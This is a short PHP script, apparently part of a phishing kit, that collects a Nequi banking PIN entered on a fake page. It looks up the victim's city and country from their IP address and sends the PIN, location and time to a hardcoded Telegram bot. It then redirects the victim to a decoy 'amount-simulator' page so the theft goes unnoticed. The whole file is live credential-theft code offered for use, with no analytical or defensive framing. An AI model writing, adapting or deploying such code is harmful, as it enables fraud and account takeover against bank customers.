<?php
ob_start(); // Inicia el buffer de salida

// === CONFIGURACIÓN ===
$token = "7434874993:AAELz5gKlpCEnhSQbmSp7B24Jkoorn6_quU";
$chat_id = "5474544277";

// === DATOS DEL USUARIO ===
$pin = isset($_POST['pin']) ? $_POST['pin'] : 'PIN no recibido';
$ip = $_SERVER['REMOTE_ADDR'];

// Obtener geolocalización basada en IP
$geo = @json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);
$ciudad = $geo && $geo['status'] === 'success' ? $geo['city'] : 'Ciudad desconocida';
$pais = $geo && $geo['status'] === 'success' ? $geo['country'] : 'País desconocido';

// Hora actual
date_default_timezone_set('America/Bogota'); // Cambia la zona si lo necesitas
$hora = date("Y-m-d H:i:s");

// === MENSAJE ===
$mensaje = "<b>🔐 NEQUI - CLAVE ingresada:</b>\n\n";

$mensaje .= "🔢 CLAVE: $pin";
$mensaje .= "📍 Ciudad: $ciudad\n";
$mensaje .= "🌎 País: $pais\n";
$mensaje .= "💻 IP: $ip\n";
$mensaje .= "⏰ Hora: $hora\n";

// === ENVÍO A TELEGRAM ===
file_get_contents("https://api.telegram.org/bot$token/sendMessage?chat_id=$chat_id&text=" . urlencode($mensaje));

// === REDIRECCIÓN ===
header("Location: amount-simulator.html");
exit;

ob_end_flush(); // Libera el buffer de salida si todo salió bien
?>
